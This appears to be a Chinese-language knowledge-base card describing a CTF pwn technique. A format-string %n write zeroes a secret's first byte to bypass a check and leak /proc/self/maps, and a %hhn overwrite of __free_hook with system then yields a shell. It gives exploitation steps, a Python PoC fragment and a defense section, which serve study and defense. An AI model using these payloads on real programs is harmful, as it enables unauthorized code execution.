---
id: binary-pwn-format-string-secret-null-terminate-bypass-check-unlock-vmmap-leak
title: 无地址泄露格式化字符串的自解锁：%n 把校验串 secret 首字节写成 0 使 strlen=0，逐字节比较循环 0 步即满足 v3==strlen(secret)，触发打印 /proc/self/maps 的泄露函数拿 PIE/heap/libc
type: scenario
domain: binary
path: binary/pwn/format-string
technique: format-string-n-zero-secret-strlen-bypass-unlock-vmmap-leak
tags:
- binary
- pwn
- format-string
- n-write
- strlen
- leak
- partial-pointer-overwrite
- proc-self-maps
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:38:51+08:00'
  notes: 已对照原文核对：input() 校验逻辑、用 %256p*0x19+%n 经栈上 0x...57000 低字节改 0x10 指向 secret 写 0x1900 使 strlen(secret)=0、第二次格式化串 %hhn 写 __free_hook=system 与 delete() 触发 free→system 均一致。校对时修正两处表述：give_vmmap 在 %n 之后的下一次 input(0x68,'\x00') 才被触发；PoC 补 last=0 初始化。dedup 仅 related 无重复；未本机复跑。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-secret-null-terminate-bypass-check-unlock-vmmap-leak/
draft: false
kb_aliases:
- '%n 清零 strlen 绕比较'
- secret 首字节置 0 绕过校验
- 解锁 vmmap 泄露
- 格式化字符串无泄露先手
- 低字节改栈上指针指向 secret
---

## 一句话结论

程序先把 secret 读进堆、把用户输入逐字节与 secret 比较，只有“相等字节数 `v3 == strlen(secret)`”时才调用会打印 `/proc/self/maps` 的泄露函数（之后才对用户输入执行 `_fprintf_chk` 格式化字符串）。当 PIE/Full RELRO/Canary/FORTIFY 全开、手上没有任何地址可泄露时，先用一次 `%n` 把 `secret` 首字节写成 0（借栈上已有的堆页指针低字节改成 `secret` 地址），使 `strlen(secret)` 变 0：比较循环 0 步直接退出且 `v3(0) == strlen(secret)(0)` 成立，泄露函数被调用并打印 maps，拿到 PIE/heap/libc 地址；之后再以已知地址走 `%hhn` 写 `__free_hook=system` 完成利用。

## 原理

- **校验逻辑**（原文 `input()`）：
```c
v1 = strlen((const char *)bss_malloc_secret) + 1;
for ( i = 0; ; ++i ) {
    v3 = i;
    if ( i >= v1 - 1 ) break;
    if ( *(secret+i) != *(user+i) ) { puts("Not Good Secret :P\n"); break; }
}
if ( v3 == strlen((const char *)bss_malloc_secret) )
    give_vmmap();                               // 打印 /proc/self/maps
_fprintf_chk((__int64)stderr, 1LL, (__int64)&size + 4);   // 之后才是格式化字符串
```
- **想法**：要进入 `give_vmmap()` 不一定真要猜中 secret；如果把 `strlen(secret)` 变成 0，`v1 = 1`，循环第一次 `i=0 >= v1-1=0` 立即 `break`，`v3=0 == strlen(secret)=0` 成立 —— 而 `%n` 恰好能把 secret 第一字节写成 `\0`。原文中 secret 是 `malloc(0x78)` 后从 `secret.txt` 读入的堆串，首字节置 0 即 `strlen=0`。
- **不知道 secret 地址怎么 `%n` 命中**：格式化字符串缓冲在栈上，栈上恰好已有与 secret 相近的指针 `0x555555757000`（堆页基址这类值）。输入缓冲的末字节（对齐到该栈槽的低字节位置）写 `\x10` 即可把该槽改成 `0x555555757010`（`x/s` 确认正是 secret），于是格式化串第 0x19 个参数就是指向 secret 的指针。
- **计数**：`"%256p"*0x19 + '%n'` 令 `%n` 写入计数 25×256=6400=0x1900；小端写 4 字节后 secret[0]=0x00、secret[1]=0x19，`strlen(secret)=0`。
- **之后**：获得 maps 后从导出分布算 PIE base、heap、libc base；第二次格式化串用 `%hhn` 逐字节把 `__free_hook` 写成 `system`，串尾接 `;sh`，`delete()` 的 `free()` 触发 `system(user_ptr)` → `;sh` 拿 shell。

## 触发条件

- 存在用户可控格式串（原文 `_fprintf_chk(stderr,1,buf)`），且 `%n` 可用（若 FORTIFY 检测拦截，可配合 `[[binary-pwn-format-string-fortify-readonly-area-fake-maps-seccomp-fd0-bypass]]` 绕过）。
- 校验/门禁分支可由“把某目标串首字节写 0”来决定（strlen/strcmp 类，比较用 `==` 判断 len 相等；见下）。
- 栈上用户缓冲附近存在可低字节改写成目标地址的指针槽（堆页基址/接近 secret 的指针；原文为 0x...57000 低字节改 0x10 → secret）。
- 校验通过后会执行一个“泄露地址”的功能（原题为打印 `/proc/self/maps` 的函数），且该泄露发生在格式化字符串执行之前。

## 利用步骤

1. 读反编译，确认 `%n` 可在校验之后的 `_fprintf_chk` 用（或先过 FORTIFY 绕过）。
2. gdb 在 `__fprintf_chk` 断点看栈：找接近 secret 的堆指针槽（如 `x/40gx $rsp`），确定低字节要改的值（原文 0x10）及该槽在输入缓冲/参数列表中的偏移（低字节落在输入缓冲尾部 → 输入长度对齐）。
3. 构造 `fmt = ("%256p"*0x19 + '%n').ljust(0xa0,'a') + '\x10'` 并发送（`input(0x120, fmt+'\x10')`）。
4. `%n` 把 0x1900 写入 secret 首 4 字节，`strlen(secret)=0`（在本次 `_fprintf_chk` 内生效，本次比较此前已失败）；之后再调用一次 `input()`（原文 `input(0x68,'\x00')`）时校验循环 0 步（`v1=1`，`v3=0==strlen(secret)`）通过 → `give_vmmap()` 打印 maps。
5. 解析 maps 得 PIE/heap/libc 基址。
6. 用第二个格式化串（`%hhn` 按字节写 `__free_hook=system`，尾部 `;sh`）再走一次流程，`delete()` 触发 `free()` → `system("...;sh")` 拿 shell。

## PoC

```python
fmt = ("%256p"*0x19+'%n').ljust(0xa0,'a')
input(0x120, fmt+'\x10')                    # 本次比较失败后在 _fprintf_chk 里 %n 写 secret[0]=0
p.recvuntil("Not Good Secret :P\n\n")       # （原文此处 recv 之后接伪造 maps 行用于 FORTIFY 绕过）
# ... 原文随后 input(0x68, '\x00') 使校验 0 步通过触发 give_vmmap()，再读取其打印的 /proc/self/maps 得 libc/heap/pie ...
# 第二次格式化串：%hhn 逐字节把 __free_hook 写成 system，末尾拼 ';sh'
fmt = ('%256p'*33)
target = libc_address + libc.symbols['system']
where  = libc_address + libc.symbols['__free_hook']
last = 0
for i in range(6):
    now = (target >> (i*8)) & 0xff
    fmt += ('%'+str((now-last) % 256)+'c'+'%hhn')
    last = now
fmt += ';sh'
fmt = fmt.ljust(0xe0, '\0')
for i in range(6):
    fmt += p64(0x31) + p64(where+i)
input(0x150, fmt+'\0')
delete()                                    # __free_hook=system → system(fmt) → ;sh
```
（以上为原文 EXP 关键片段整理，未在本机复跑。）

## 变体与关联

- 关联：FORTIFY 拦截 `%n` 时的绕过见 `[[binary-pwn-format-string-fortify-readonly-area-fake-maps-seccomp-fd0-bypass]]`（原文两条技巧配合使用）。
- 关联：格式化字符串写 `__free_hook` 的通用做法见 `binary-pwn-format-string-freehook-printf-stack-leak` 等 format-string 卡；本卡的新意是“无泄露如何先拿到地址”：不是 leak 本身，而是用 `%n` 破坏校验串的 NUL 终止。
- 变体：`%n` 也可把 secret 的第一字节改成 `\x00` 之外的使 `strcmp` 提前返回 0 的值（需按比较实现调）；若 secret 在 bss/只读区则 `%n` 不可写，需换目标。
- 变体：栈上无近 secret 指针时，可用栈上已有的任意可低字节指向目标的指针（页基址、栈帧指针）或配合部分覆盖思路。

## 检测与防御

- 校验不要把 `strlen(secret)` 与循环计数的相等关系当门禁（用 `memcmp==0` 且循环次数绑定原长度）；比较前把 secret 长度缓存成常量。
- 格式化串仅用常量格式；`%n` 全部禁用（编译 `-Wformat-security` 之外应在逻辑上杜绝可控格式串）。
- 检测：`%n` 类格式化串导致 `strlen`/校验提前结束、随后出现 `/proc/self/maps` 输出，即为可疑链；敏感函数（打印 maps）不要放在“校验通过后”的同一请求路径里。
